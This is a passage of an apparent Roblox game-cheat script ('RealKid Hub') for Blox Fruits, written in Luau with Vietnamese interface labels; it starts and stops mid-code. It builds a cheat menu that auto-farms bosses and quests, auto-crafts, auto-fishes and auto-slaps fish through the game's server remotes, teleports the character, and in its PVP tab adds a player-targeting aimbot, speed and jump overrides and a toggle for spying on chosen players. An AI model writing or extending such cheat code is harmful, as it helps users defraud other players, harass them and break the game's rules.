			task.spawn(function()
				while task.wait(Sec) do
					if not _G.Auto_Rainbow_Haki then
						continue
					end

					local character = plr.Character
					local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")

					if not humanoidRootPart then
						continue
					end

					if v12() and not v9 then
						replicated.Remotes.CommF_:InvokeServer("AbandonQuest")
						task.wait(0.5)
					elseif v9 == nil then
						if _G.GetQFast then
							replicated.Remotes.CommF_:InvokeServer("HornedMan", "Bet")
						else
							local cframe = CFrame.new(-11892.07, 930.57, -8760.15)

							if (humanoidRootPart.Position - cframe.Position).Magnitude > 5 then
								_tp(cframe)
							else
								task.wait(1)
								replicated.Remotes.CommF_:InvokeServer("HornedMan", "Bet")
							end
						end
					else
						local v49, auto_Rainbow_Haki, v50, v51, name, _tp2, v52

						if v10("Stone", false) then
							v49 = GetConnectionEnemies("Stone")

							if v49 and v49:FindFirstChild("Humanoid") and v49.Humanoid.Health > 0 then
								repeat
									task.wait()
									v6.Kill(v49, _G.Auto_Rainbow_Haki)
									BringEnemy()
									auto_Rainbow_Haki = _G.Auto_Rainbow_Haki

									if auto_Rainbow_Haki then
										v50 = not v49.Parent
									else
										v50 = not auto_Rainbow_Haki
									end

									v51 = v50 or v49.Humanoid.Health <= 0

									if not v51 then
										name = v49.Name
										v51 = not v10(name, false)
									end
								until v51
							else
								_tp2 = _tp
								local newCFrame = CFrame.new
								v52 = table.pack(newCFrame(
									-1086.1,
									38.8,
									6768.7,
									0.023,
									-0.592,
									0.805,
									0,
									0.805,
									0.592,
									-0.999,
									-0.013,
									0.018
								))
								_tp2(table.unpack(v52, 1, v52.n))
							end
						elseif v10("Hydra Leader", false) then
							v49 = GetConnectionEnemies("Hydra Leader")

							if v49 and v49:FindFirstChild("Humanoid") and v49.Humanoid.Health > 0 then
								repeat
									task.wait()
									v6.Kill(v49, _G.Auto_Rainbow_Haki)
									BringEnemy()
									auto_Rainbow_Haki = _G.Auto_Rainbow_Haki

									if auto_Rainbow_Haki then
										v50 = not v49.Parent
									else
										v50 = not auto_Rainbow_Haki
									end

									v51 = v50 or v49.Humanoid.Health <= 0

									if not v51 then
										name = v49.Name
										v51 = not v10(name, false)
									end
								until v51
							else
								_tp2 = _tp
								local newCFrame = CFrame.new
								v52 = table.pack(newCFrame(5821.8, 1019, -73.7))
								_tp2(table.unpack(v52, 1, v52.n))
							end
						else
							local newCFrame, v53, v54, v55

							if v10("Kilo Admiral", false) then
								v49 = GetConnectionEnemies("Kilo Admiral")

								if v49 and v49:FindFirstChild("Humanoid") and v49.Humanoid.Health > 0 then
									repeat
										task.wait()
										v6.Kill(v49, _G.Auto_Rainbow_Haki)
										BringEnemy()
										auto_Rainbow_Haki = _G.Auto_Rainbow_Haki

										if auto_Rainbow_Haki then
											v50 = not v49.Parent
										else
											v50 = not auto_Rainbow_Haki
										end

										v51 = v50 or v49.Humanoid.Health <= 0

										if not v51 then
											name = v49.Name
											v51 = not v10(name, false)
										end
									until v51
								else
									_tp2 = _tp
									newCFrame = CFrame.new
									v53 = 2877.6
									v54 = 423.5
									v55 = -7207.3
									v52 = table.pack(newCFrame(v53, v54, v55))
									_tp2(table.unpack(v52, 1, v52.n))
								end
							elseif v10("Captain Elephant", false) then
								v49 = GetConnectionEnemies("Captain Elephant")

								if v49 and v49:FindFirstChild("Humanoid") and v49.Humanoid.Health > 0 then
									repeat
										task.wait()
										v6.Kill(v49, _G.Auto_Rainbow_Haki)
										BringEnemy()
										auto_Rainbow_Haki = _G.Auto_Rainbow_Haki

										if auto_Rainbow_Haki then
											v50 = not v49.Parent
										else
											v50 = not auto_Rainbow_Haki
										end

										v51 = v50 or v49.Humanoid.Health <= 0

										if not v51 then
											name = v49.Name
											v51 = not v10(name, false)
										end
									until v51
								else
									_tp2 = _tp
									newCFrame = CFrame.new
									v53 = -13376.7
									v54 = 433.2
									v55 = -8071.3
									v52 = table.pack(newCFrame(v53, v54, v55))
									_tp2(table.unpack(v52, 1, v52.n))
								end
							elseif v10("Beautiful Pirate", false) then
								v49 = GetConnectionEnemies("Beautiful Pirate")

								if v49 and v49:FindFirstChild("Humanoid") and v49.Humanoid.Health > 0 then
									repeat
										task.wait()
										v6.Kill(v49, _G.Auto_Rainbow_Haki)
										BringEnemy()
										auto_Rainbow_Haki = _G.Auto_Rainbow_Haki

										if auto_Rainbow_Haki then
											v50 = not v49.Parent
										else
											v50 = not auto_Rainbow_Haki
										end

										v51 = v50 or v49.Humanoid.Health <= 0

										if not v51 then
											name = v49.Name
											v51 = not v10(name, false)
										end
									until v51
								else
									_tp2 = _tp
									local newCFrame2 = CFrame.new
									v52 = table.pack(newCFrame2(5283.6, 22.6, -110.8))
									_tp2(table.unpack(v52, 1, v52.n))
								end
							end
						end
					end
				end
			end)
			callback3:AddToggle({
				Name = "Accept Rainbow Quest Faster",
				Description = "Nhận nhiệm vụ nhanh",
				Default = false,
				Flag = "AcceptRainbowQuest",
				Callback = function(getQFast)
					_G.GetQFast = getQFast
				end,
			})
		end

		Players = v32:MakeTab({ Title = "Stack Farming", Icon = "pencil" })
		Players:AddSection("Quest Farming")
		Players:AddToggle({
			FarmFlags = { "TravelDres" },
			Name = "Auto Travel Dressrosa",
			Description = "Tự động lên sea 2 (yêu cầu level 700)",
			Default = false,
			Flag = "auto_travel_dressrosa",
			Callback = function(travelDres)
				_G.TravelDres = travelDres
			end,
		})
		Players:AddToggle({
			FarmFlags = { "AutoZou" },
			Name = "Auto Zou Quest",
			Description = "Tự động lên sea 3 (yêu cầu level 1500)",
			Default = false,
			Flag = "auto_zou_quest",
			Callback = function(autoZou)
				_G.AutoZou = autoZou
			end,
		})
		Players:AddSection("Multi Farm")
		local v219 = Players:AddParagraph("Elites Process", "Đang tải tiến độ...")
		task.spawn(function()
			while task.wait(1) do
				pcall(function()
					local ReplicatedStorage = game:GetService("ReplicatedStorage")
					local v50 = ReplicatedStorage.Remotes.CommF_:InvokeServer("EliteHunter", "Progress")

					if v50 then
						v219:SetDesc("Tiến độ Elite: " .. tostring(v50))
					else
						v219:SetDesc("Tiến độ Elite: Chưa có dữ liệu")
					end
				end)
			end
		end)
		Players:AddToggle({
			FarmFlags = { "FarmEliteHunt" },
			Name = "Auto Elite Quest",
			Description = "Auto Farm Elite Hunter",
			Default = false,
			Flag = "AutoEliteQuest",
			Callback = function(farmEliteHunt)
				_G.FarmEliteHunt = farmEliteHunt
			end,
		})
		Players:AddToggle({
			FarmFlags = { "AutoMiror" },
			Name = "Auto Dough King",
			Description = "Farm Vua Bột",
			Default = false,
			Flag = "AutoMirror",
			Callback = function(autoMiror)
				_G.AutoMiror = autoMiror
			end,
		})
		Players:AddToggle({
			FarmFlags = { "AutoStackDarkbeard" },
			Name = "Auto Darkbeard",
			Description = "Tự động đánh Darkbeard",
			Default = false,
			Flag = "AutoStackDarkbeard",
			Callback = function(autoStackDarkbeard)
				_G.AutoStackDarkbeard = autoStackDarkbeard
			end,
		})
		Players:AddToggle({
			FarmFlags = { "AutoRipIngay" },
			Name = "Auto Farm Rip_indra",
			Description = "Tự động đánh Rip_indra",
			Default = false,
			Flag = "AutoValkyrie",
			Callback = function(autoRipIngay)
				_G.AutoRipIngay = autoRipIngay
			end,
		})
		Players:AddToggle({
			Name = "Auto Craft Item Shark Anchor",
			Description = "Tự động tạo item Shark Anchor",
			Default = false,
			Callback = function(autoCraftAnchor)
				_G.AutoCraftAnchor = autoCraftAnchor

				if not autoCraftAnchor then
					return
				end

				task.spawn(function()
					local rfCraft = game:GetService("ReplicatedStorage"):WaitForChild("Modules"):WaitForChild("Net"):WaitForChild("RF/Craft")

					while _G.AutoCraftAnchor do
						task.wait(1.5)

						if GetIn("Monster Magnet") then
							_G.AutoCraftAnchor = false
							v32:Notify({
								Title = "Hệ Thống Craft",
								Content = "Đã có Monster Magnet! Tự động dừng.",
								Image = "rbxassetid://96220014754961",
								Duration = 5,
							})
							break
						end

						if GetIn("Terror Jaw") then
							rfCraft:InvokeServer("Craft", "SharkAnchor", 1, {})
							v32:Notify({
								Title = "RealKid Hub Craft",
								Content = "Đang chế: Monster Magnet!",
								Image = "rbxassetid://96220014754961",
								Duration = 5,
							})
						else
							local notify, v50, v51

							if GetIn("Shark Tooth Necklace") then
								rfCraft:InvokeServer("Craft", "TerrorJaw", 1, {})
								notify = v32.Notify
								v50 = v32
								v51 = {
									Title = "RealKid Hub Craft",
									Content = "Đang chế: Terror Jaw...",
									Image = "rbxassetid://96220014754961",
									Duration = 4,
								}
							else
								rfCraft:InvokeServer("Craft", "ToothNecklace", 1, {})
								notify = v32.Notify
								v50 = v32
								v51 = {
									Title = "RealKid Hub Craft",
									Content = "Đang chế: Shark Tooth Necklace...",
									Image = "rbxassetid://96220014754961",
									Duration = 4,
								}
							end

							notify(v50, v51)
						end

						task.wait(60)
					end
				end)
			end,
		})
		Players:AddToggle({
			FarmFlags = { "AutoFactory" },
			Name = "Auto Factory Raid",
			Description = "Đánh Nhà Máy tự động",
			Default = false,
			Flag = "auto_factory_raid",
			Callback = function(autoFactory)
				_G.AutoFactory = autoFactory
			end,
		})
		Players = v32:MakeTab({ Title = "PVP", Icon = "skull" })
		Players:AddSection("Combat / Aimbot")
		local v220 = Players:AddParagraph("All Players On Server :", "")
		task.spawn(function()
			while task.wait(Sec) do
				pcall(function()
					local pairs = pairs
					local Players2 = game:GetService("Players")

					for k in pairs(Players2:GetPlayers()) do
						local setDesc, v51, v52, v53, v54

						if k == 12 then
							setDesc = v220.SetDesc
							v51 = v220
							v52 = "All Players :"
							v53 = " "
							v54 = " / 12 [Max]"
						elseif k == 1 then
							setDesc = v220.SetDesc
							v51 = v220
							v52 = "All Players  :"
							v53 = " "
							v54 = " / 12"
						else
							v220:SetDesc("All Players  :" .. " " .. k .. " / 12")
							continue
						end

						setDesc(v51, v52 .. v53 .. k .. v54)
					end
				end)
			end
		end)
		local v221 = Players:AddParagraph("Aimbot Status :", "")

		local function v222(): string
			if not _G.AimCam then
				if not _G.AimbotGun then
					return ""
				end

				return "Aimbot Guns"
			end

			return "Aimbot Camera"
		end

		task.spawn(function()
			while task.wait(0.2) do
				pcall(function()
					if _G.AimMethod then
						v221:SetDesc("Aimbot - Skills : True")
					elseif not (_G.AimCam or _G.AimbotGun) then
						v221:SetDesc("Aimbot - Skills : False")
					elseif _G.AimMethod then
						v221:SetDesc("Aimbot - Skills |" .. v222() .. " :True")
					else
						v221:SetDesc("Aimbot - Skills : False")
					end
				end)
			end
		end)
		v2 = pairs
		v179 = game:GetService("Players")
		v3 = {}

		for _, v53 in v2(v179:GetChildren()) do
			table.insert(v3, v53.Name)
		end

		local v223 = Players:AddDropdown({
			Name = "Choose Players",
			Options = v3,
			Multi = false,
			Flag = "SelectPlayer",
			Callback = function(playersList)
				_G.PlayersList = playersList
			end,
		})
		Players:AddButton({
			Name = "Refresh Players",
			Description = "Làm mới danh sách người chơi",
			Callback = function()
				pcall(function()
					local pairs = pairs
					local Players2 = game:GetService("Players")
					local names = {}

					for _, player in pairs(Players2:GetPlayers()) do
						table.insert(names, player.Name)
					end

					v223:Refresh(names)
				end)
			end,
		})
		Players:AddToggle({
			FarmFlags = { "TpPly" },
			Name = "Teleport to choose players",
			Description = "Bay đến người chơi đã chọn",
			Default = false,
			Flag = "TeleportToPlayer",
			Callback = function(tpPly)
				_G.TpPly = tpPly
				pcall(function()
					if _G.TpPly then
						repeat
							task.wait()
							local _tp = _tp
							local Players2 = game:GetService("Players")
							_tp(Players2[_G.PlayersList].Character.HumanoidRootPart.CFrame)
						until not _G.TpPly
					end
				end)
			end,
		})
		Players:AddToggle({
			Name = "Spectate Choose Players",
			Description = "Rình tắm người chơi đã chọn",
			Default = false,
			Flag = "SpectatePlayer",
			Callback = function(p)
				SpectatePlys = p

				repeat
					task.wait(0.1)
					local camera = workspace.Camera
					local Players2 = game:GetService("Players")
					camera.CameraSubject = Players2:FindFirstChild(_G.PlayersList).Character.Humanoid
				until SpectatePlys == false

				workspace.Camera.CameraSubject = plr.Character.Humanoid
			end,
		})
		v2 = Instance.new("ScreenGui")
		v2.Name = "RealKidPvPAimCircle"
		v2.IgnoreGuiInset = true
		v2.ResetOnSpawn = false
		v2.DisplayOrder = 100
		v2.Parent = plr:WaitForChild("PlayerGui")
		local parent2 = Instance.new("Frame")
		parent2.Name = "AimCircle"
		parent2.AnchorPoint = Vector2.new(0.5, 0.5)
		parent2.Position = UDim2.new(0.5, 0, 0.5, 0)
		parent2.BackgroundTransparency = 1
		parent2.BorderSizePixel = 0
		parent2.Visible = false
		parent2.Parent = v2
		v2 = Instance.new("UICorner")
		v2.CornerRadius = UDim.new(0.5, 0)
		v2.Parent = parent2
		v2 = Instance.new("UIStroke")
		v2.Color = Color3.new(0, 0.6666666865348816, 1)
		v2.Thickness = 2
		v2.Parent = parent2
		local v225 = math.clamp(tonumber(getgenv().Flags.PvPAimRadius) or 150, 50, 500)
		parent2.Size = UDim2.fromOffset(v225 * 2, v225 * 2)
		Players:AddDropdown({
			Name = "Aim Mode",
			Options = { "360 Degrees", "In Circle" },
			Default = "In Circle",
			Flag = "PvPAimMode",
			Callback = function(p)
				local parent = parent2
				local aimMethod = _G.AimMethod == true

				if aimMethod then
					parent.Visible = p == "In Circle"
				else
					parent.Visible = aimMethod
				end
			end,
		})
		Players:AddSlider({
			Name = "Bán kính vòng aim PvP (px)",
			Flag = "PvPAimRadius",
			Default = 150,
			Min = 50,
			Max = 500,
			Increase = 1,
			Callback = function(p)
				v225 = p
				parent2.Size = UDim2.fromOffset(p * 2, p * 2)
			end,
		})
		Players:AddToggle({
			Name = "Aimbot Skills",
			Description = "Bật Aim Bot Skills",
			Default = false,
			Callback = function(aimMethod)
				_G.AimMethod = aimMethod

				if aimMethod then
					return
				else
					local v55 = getgenv()
					local _g = _G
					v55.Mousepos = nil
					_g.AimTarget = nil
					local Global = require(replicated.Global)
					Global.updateMouseWrapper()
				end
			end,
		})
		local v226 = require(replicated.Mouse)

		local function v227()
			parent2.Visible = _G.AimMethod == true and getgenv().Flags.PvPAimMode ~= "360 Degrees"

			if not _G.AimMethod then
				return
			end

			pcall(function()
				local character = plr.Character
				local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")

				if not humanoidRootPart then
					return
				end

				local aimTarget
				local v56 = 1000
				local pairs = pairs
				local Players2 = game:GetService("Players")

				for _, player in pairs(Players2:GetPlayers()) do
					if not (player ~= plr and player.Character and player.Character:FindFirstChild("HumanoidRootPart")) then
						continue
					end

					local team = tostring(plr.Team)
					local team2 = tostring(player.Team)
					local v57 = team2 ~= team

					if not v57 then
						v57 = team == "Pirates" and team2 == "Pirates"
					end

					local humanoid = player.Character:FindFirstChild("Humanoid")

					if not (v57 and humanoid and humanoid.Health > 0) then
						continue
					end

					local humanoidRootPart2 = player.Character.HumanoidRootPart
					local magnitude = (humanoidRootPart2.Position - humanoidRootPart.Position).Magnitude
					local worldToViewportPoint, v58 = workspace.CurrentCamera:WorldToViewportPoint(humanoidRootPart2.Position)
					local magnitude2 = (Vector2.new(worldToViewportPoint.X, worldToViewportPoint.Y) - workspace.CurrentCamera.ViewportSize / 2).Magnitude
					local v59

					if getgenv().Flags.PvPAimMode == "360 Degrees" then
						v59 = magnitude < v56
					elseif v58 and magnitude2 <= v225 then
						v59 = magnitude < v56
					else
						continue
					end

					if not v59 then
						continue
					end

					aimTarget = humanoidRootPart2
					v56 = magnitude
				end

				if aimTarget then
					local getgenv = getgenv()
					getgenv.Mousepos = CFrame.new(aimTarget.Position, aimTarget.Position + aimTarget.Velocity / 0.5)
					_G.AimTarget = aimTarget
					v226.Hit = aimTarget.CFrame
					v226.Target = aimTarget.Parent
				else
					local getgenv = getgenv()
					getgenv.Mousepos = nil
					_G.AimTarget = nil
					local Global = require(replicated.Global)
					Global.updateMouseWrapper()
				end
			end)
		end

		RunSer.RenderStepped:Connect(v227)
		task.spawn(function()
			while task.wait() do
				v227()
			end
		end)
		getgenv().WalkSpeed = 16
		getgenv().JumpPower = 50
		local v228 = {}
		v228.WalkSpeed = { Def = 16, On = false, Conn = nil, CharConn = nil }
		v228.JumpPower = { Def = 50, On = false, Conn = nil, CharConn = nil }

		local function v229(propertyName, p)
			local v56 = v228[propertyName]

			if not v56.On then
				return
			end

			local v57 = p or plr.Character
			local humanoid = v57 and v57:WaitForChild("Humanoid", 5)

			if humanoid then
				if propertyName == "JumpPower" then
					humanoid.UseJumpPower = true
				end

				humanoid[propertyName] = getgenv()[propertyName]

				if v56.Conn then
					v56.Conn:Disconnect()
				end

				v56.Conn = humanoid:GetPropertyChangedSignal(propertyName):Connect(function()
					if not v56.On then
						return
					end

					if humanoid[propertyName] == getgenv()[propertyName] then
						return
					end

					humanoid[propertyName] = getgenv()[propertyName]
				end)
			end
		end

		local function v230(key, on)
			local v56 = v228[key]
			v56.On = on

			if on then
				v229(key)

				if not v56.CharConn then
					v56.CharConn = plr.CharacterAdded:Connect(function(character)
						v229(key, character)
					end)
				end
			else
				if v56.Conn then
					v56.Conn:Disconnect()
					v56.Conn = nil
				end

				if v56.CharConn then
					v56.CharConn:Disconnect()
					v56.CharConn = nil
				end

				local humanoid = plr.Character and plr.Character:FindFirstChildOfClass("Humanoid")

				if not humanoid then
					return
				end

				humanoid[key] = v56.Def
			end
		end

		Players:AddToggle({
			Name = "Change Speed",
			Description = "Thay đổi tốc độ di chuyển",
			Flag = "WalkSpeed",
			Default = false,
			Callback = function(on)
				v230("WalkSpeed", on)
			end,
		})
		Players:AddSlider({
			Name = "Speed",
			Description = "Chọn tốc độ di chuyển cho nhân vật",
			Flag = "WalkSpeedSliderV2",
			Default = 100,
			Min = 100,
			Max = 250,
			Increase = 1,
			Callback = function(walkSpeed)
				local getgenv = getgenv()
				getgenv.WalkSpeed = walkSpeed

				if not v228.WalkSpeed.On then
					return
				end

				v229("WalkSpeed")
			end,
		})
		Players:AddToggle({
			Name = "Change Jump Power",
			Description = "Bật/tắt nhảy cao",
			Flag = "JumpPower",
			Default = false,
			Callback = function(on)
				v230("JumpPower", on)
			end,
		})
		Players:AddSlider({
			Name = "Jump Power",
			Description = "Chọn lực nhảy cho nhân vật",
			Flag = "JumpPowerSliderV2",
			Default = 50,
			Min = 50,
			Max = 250,
			Increase = 1,
			Callback = function(jumpPower)
				local getgenv = getgenv()
				getgenv.JumpPower = jumpPower

				if not v228.JumpPower.On then
					return
				end

				v229("JumpPower")
			end,
		})
		Players:AddToggle({
			Name = "Walk On Water",
			Description = "Đi trên nước",
			Default = true,
			Callback = function(walkWater)
				local getgenv_2 = getgenv()
				getgenv_2.WalkWater = walkWater
				local Workspace = game:GetService("Workspace")
				local waterBasePlane = Workspace.Map["WaterBase-Plane"]

				if getgenv().WalkWater then
					waterBasePlane.Size = Vector3.new(1000, 112, 1000)
				else
					waterBasePlane.Size = Vector3.new(1000, 80, 1000)
				end
			end,
		})
		Players = { "Fishing Rod", "Gold Rod", "Shark Rod", "Shell Rod", "Treasure Rod" }
		v2 = {
			"Basic Bait",
			"Kelp Bait",
			"Good Bait",
			"Abyssal Bait",
			"Frozen Bait",
			"Epic Bait",
			"Carnivore Bait",
		}
		v179 = v32:MakeTab({ Title = "Fishing/Slap Fish", Icon = "anchor" })
		local v231 = replicated:WaitForChild("Modules"):WaitForChild("Net")
		v3 = replicated:WaitForChild("FishReplicated")
		local v232 = v3:FindFirstChild("FishingRequest")
		v3 = v3:WaitForChild("FishingClient")
		local v233 = require(v3:WaitForChild("Config"))
		v3 = replicated:WaitForChild("Util")
		local v234 = require(v3:WaitForChild("GetWaterHeightAtLocation"))
		local v235 = v231:FindFirstChild("RF/JobsRemoteFunction")
		local v236 = v231:FindFirstChild("RF/Craft")

		local function v237()
			if not v235 then
				return false
			end

			pcall(function()
				v235:InvokeServer("FishingNPC", "FirstTimeFreeRod")

				if not _G.SelectedRod then
					return
				end

				v235:InvokeServer("LoadItem", _G.SelectedRod, { "Gear" })
			end)
			task.wait(0.5)
			local fishingData = plr:FindFirstChild("Data") and plr.Data:FindFirstChild("FishingData")

			if not fishingData then
				return fishingData
			end

			if
				fishingData:GetAttribute("SelectedBait") == "None"
				or fishingData:GetAttribute("SelectedBait") == nil
			then
				local success, result = pcall(function()
					return GetInventoryByType("Bait")
				end)

				if success and result then
					for _, v56 in pairs(result) do
						if v56.Type == "Bait" and v56.Name == _G.SelectedBait then
							replicated.Remotes.CommF_:InvokeServer("LoadItem", v56.Name, { "Usables" })
							local child = plr.Character and plr.Character:FindFirstChild(_G.SelectedRod)
							local humanoid = plr.Character and plr.Character:FindFirstChildOfClass("Humanoid")

							if not child then
								return false
							end

							if
								(child:GetAttribute("ServerState") or child:GetAttribute("State")) ~= "StartCasting"
								or not humanoid
							then
								return false
							end

							humanoid:UnequipTools()
							return false
						end
					end
				end

				if not v236 then
					return false
				end

				if not _G.SelectedBait then
					return false
				end

				v236:InvokeServer("Craft", _G.SelectedBait, 1)
				task.wait(2)
				return false
			else
				local selected = fishingData:GetAttribute("SelectedBait") ~= "None"

				if not selected then
					return selected
				end

				return fishingData:GetAttribute("SelectedBait") ~= nil
			end
		end

		local function v238()
			local character = plr.Character

			if not character then
				return
			end

			local humanoid = character:FindFirstChildOfClass("Humanoid")

			if character:FindFirstChild(_G.SelectedRod) then
				return
			else
				local child = plr.Backpack:FindFirstChild(_G.SelectedRod)

				if not (child and humanoid) then
					return
				end

				humanoid:EquipTool(child)
				task.wait(0.3)
			end
		end

		local function v239()
			local character = plr.Character

			if not character then
				return
			end

			local humanoidRootPart = character:WaitForChild("HumanoidRootPart")
			local v56 = v234(humanoidRootPart.Position)
			local v57 = humanoidRootPart.CFrame.LookVector * (v233.Rod.MaxLaunchDistance or 50)
			local _, v58 = workspace:FindPartOnRayWithIgnoreList(Ray.new(character.Head.Position, v57), {
				character,
				workspace.Characters,
				workspace.Enemies,
			})

			if not v58 then
				return humanoidRootPart.Position + Vector3.new(0, -10, 0)
			end

			return Vector3.new(v58.X, math.max(v58.Y, v56), v58.Z)
		end

		local function v240()
			if not v232 then
				return
			end

			pcall(function()
				v232:InvokeServer("StartCasting")
				task.wait(0.7)
				v232:InvokeServer("CastLineAtLocation", v239(), 100, true)
			end)
		end

		local function v241()
			if not v232 then
				return
			end

			pcall(function()
				v232:InvokeServer("Catching", true, { fastBite = true })
				task.wait(2)
				v232:InvokeServer("Catch", 1, 1, 1)
				v232:InvokeServer("Catch", 1, 0, 1)
			end)
		end

		task.spawn(function()
			local module = require(v231)
			module:RemoteEvent("FishingRemote", true).OnClientEvent:Connect(function(p, p2)
				if p ~= plr then
					return
				end

				if p2 ~= "SpawnFishOnBob" then
					return
				end

				if not _G.AutoFishing then
					return
				end

				task.wait(0.2)

				if not _G.AutoFishing then
					return
				end

				v241()
			end)
		end)
		_G.SelectedRod = Players[1]
		_G.SelectedBait = v2[1]
		v179:AddSection("Câu Cá/Fishing Không hoạt ảnh")
		v179:AddDropdown({
			Name = "Chọn Cần Câu",
			Description = "Chọn loại cần câu để sử dụng",
			Options = Players,
			Default = Players[1],
			Flag = "RodSelection",
			Callback = function(p)
				_G.SelectedRod = tostring(p)
			end,
		})
		v179:AddDropdown({
			Name = "Chọn Mồi Câu",
			Description = "Chọn loại mồi để sử dụng khi câu cá",
			Options = v2,
			Default = v2[1],
			Flag = "BaitSelection",
			Callback = function(p)
				_G.SelectedBait = tostring(p)
			end,
		})
		v179:AddToggle({
			Name = "Auto Z Skill",
			Description = "Tự động dùng chiêu Z",
			Default = false,
			Callback = function(autoRageZ)
				local getgenv = getgenv()
				getgenv.AutoRageZ = autoRageZ
			end,
		})
		local v56 = 657956238
		task.spawn(function()
			local rfJobToolAbilities = v231:WaitForChild("RF/JobToolAbilities")

			while task.wait(0.1) do
				if getgenv().AutoRageZ then
					pcall(function()
						if plr.PlayerGui.Main.Skills.Rage.Bar.Trans.Size.X.Scale ~= 1 then
							return
						end

						rfJobToolAbilities:InvokeServer("Z", true)
						task.wait(1)
					end)
				end
			end
		end)
		v179:AddToggle({
			Name = "Auto Fishing Quest",
			Description = "Tự nhận quest câu cá",
			Default = false,
			Callback = function(autoQuestFishing)
				local getgenv = getgenv()
				getgenv.AutoQuestFishing = autoQuestFishing
			end,
		})
		v179:AddToggle({
			Name = "Auto Sell Fish",
			Description = "Tự động bán cá mỗi 5 giây",
			Default = false,
			Flag = "AutoSellFish",
			Callback = function(autoSellFish)
				local getgenv = getgenv()
				getgenv.AutoSellFish = autoSellFish
			end,
		})
		task.spawn(function()
			while task.wait(5) do
				if getgenv().AutoSellFish then
					pcall(function()
						v235:InvokeServer("FishingNPC", "SellFish")
					end)
				end
			end
		end)
		v179:AddToggle({
			FarmFlags = { "AutoTweenEventFishingSpot" },
			Name = "Auto Tween To Event Fishing Spot",
			Description = "Tự bay đến Golden Vortex để câu rương event",
			Default = false,
			Flag = "AutoTweenEventFishingSpot",
			Callback = function(autoTweenEventFishingSpot)
				_G.AutoTweenEventFishingSpot = autoTweenEventFishingSpot
			end,
		})
		task.spawn(function()
			local v57 = 20

			while task.wait(1) do
				if getgenv().AutoQuestFishing then
					if v57 >= 20 then
						pcall(function()
							v235:InvokeServer("FishingNPC", "Angler", "Speak")
							task.wait(0.5)
							v235:InvokeServer("FishingNPC", "Angler", "AskQuest")
							task.wait(0.5)
							v235:InvokeServer("FishingNPC", "Angler", "CheckQuest")
						end)
						v57 = 0
					end

					v57 += 1
				else
					v57 = 20
				end
			end
		end)
		v179:AddToggle({
			FarmFlags = { "AutoFishing" },
			Name = "Tự Động Câu Cá",
			Description = "Tự động thực hiện câu cá",
			Default = false,
			Callback = function(autoFishing)
				_G.AutoFishing = autoFishing

				if not autoFishing then
					return
				end

				task.spawn(function()
					while _G.AutoFishing do
						task.wait(0.5)
						pcall(function()
							local character = game.Players.LocalPlayer.Character
								or game.Players.LocalPlayer.CharacterAdded:Wait()

							if not character then
								return
							end

							local part = workspace:FindFirstChild("ActiveFishingSpots")
								and workspace.ActiveFishingSpots:FindFirstChild("GoldenVortex")

							if part and not part:IsA("BasePart") then
								part = part.PrimaryPart
							end

							local humanoidRootPart = character:FindFirstChild("HumanoidRootPart")

							if
								_G.AutoTweenEventFishingSpot
								and part
								and humanoidRootPart
								and (humanoidRootPart.Position - part.Position).Magnitude > 15
							then
								_tp(CFrame.new(part.Position))
								return
							end

							if not v237() then
								return
							end

							v238()
							local child = character:FindFirstChild(_G.SelectedRod)

							if not child then
								return
							end

							local serverState = child:GetAttribute("ServerState") or child:GetAttribute("State")

							if serverState ~= "ReeledIn" and serverState ~= "Idle" and serverState then
								return
							end

							if not (_G.AutoTweenEventFishingSpot and part and humanoidRootPart) then
								v240()
								return
							end

							local vector3 = Vector3.new(part.Position.X, humanoidRootPart.Position.Y, part.Position.Z)

							if (vector3 - humanoidRootPart.Position).Magnitude > 0.1 then
								humanoidRootPart.CFrame = CFrame.lookAt(humanoidRootPart.Position, vector3)
							end

							v240()
						end)
					end
				end)
			end,
		})
		v179:AddSection("Vả Cá/Slap Fish Event")
		Vector3.new(5260145 / 512, -2156.578125, 9630.796875)
		local v242 = Vector3.new(5260145 / 512, -2156.578125, 9630.796875)
		v179:AddToggle({
			FarmFlags = { "Auto_GoTo_NPC" },
			Name = "Auto Teleport to Sharkman Master",
			Description = "Tự động bay đến vị trí NPC Sharkman Master",
			Default = false,
			Flag = "GoToSharkmanNPC",
			Callback = function(auto_GoTo_NPC)
				_G.Auto_GoTo_NPC = auto_GoTo_NPC
			end,
		})
		task.spawn(function()
			while task.wait(0.5) do
				pcall(function()
					if not _G.Auto_GoTo_NPC then
						return
					end

					local humanoidRootPart = plr.Character and plr.Character:FindFirstChild("HumanoidRootPart")

					if not humanoidRootPart then
						return
					end

					local position = typeof(v242) == "CFrame" and v242.Position or v242

					if not ((humanoidRootPart.Position - position).Magnitude > 10) then
						return
					end

					_tp(CFrame.new(position))
				end)
			end
		end)

		if _G.SlapDodgeConnection then
			_G.SlapDodgeConnection:Disconnect()
		end

		if _G.SlapDodgeState then
			for _, connection in pairs(_G.SlapDodgeState.Connections) do
				connection:Disconnect()
			end
		end

		local slapDodgeState = {}
		slapDodgeState.Connections = {}
		_G.SlapDodgeState = slapDodgeState
		v179:AddToggle({
			Name = "Auto Slap Fish",
			Description = "Tự Động Vả Cá",
			Default = false,
			Flag = "AutoSlapDodgeAABB",
			Callback = function(auto_Slap_Dodge)
				_G.Auto_Slap_Dodge = auto_Slap_Dodge
			end,
		})

		Players = function(remoteEvent)
			if remoteEvent.Name ~= "RemoteEvent" then
				return
			end

			if not remoteEvent:IsA("RemoteEvent") then
				return
			end

			if remoteEvent ~= slapDodgeState.Remote then
				if slapDodgeState.Connections.Remote then
					slapDodgeState.Connections.Remote:Disconnect()
				end

				slapDodgeState.Remote = remoteEvent
				slapDodgeState.Round = nil
				slapDodgeState.Connections.Remote = remoteEvent.OnClientEvent:Connect(function(p, _, _, p2)
					if p == "killBar" then
						slapDodgeState.Round = nil
					elseif p == "continueScreen" then
						slapDodgeState.Round = nil
					else
						if p ~= "startBar" then
							return
						end

						slapDodgeState.Round = nil

						if p2 ~= plr then
							return
						end

						slapDodgeState.Round = { Acted = false }
					end
				end)
			end
		end

		slapDodgeState.Connections.ChildAdded = plr.ChildAdded:Connect(Players)
		v2 = plr:FindFirstChild("RemoteEvent")

		if v2 then
			Players(v2)
		end

		_G.SlapDodgeConnection = RunSer.RenderStepped:Connect(function()
			local round = slapDodgeState.Round

			if not (_G.Auto_Slap_Dodge and round) then
				return
			end

			if round.Acted then
				return
			end

			if slapDodgeState.Remote.Parent ~= plr then
				return
			end

			local fishSlapMinigame = plr.PlayerGui:FindFirstChild("FishSlapMinigame")
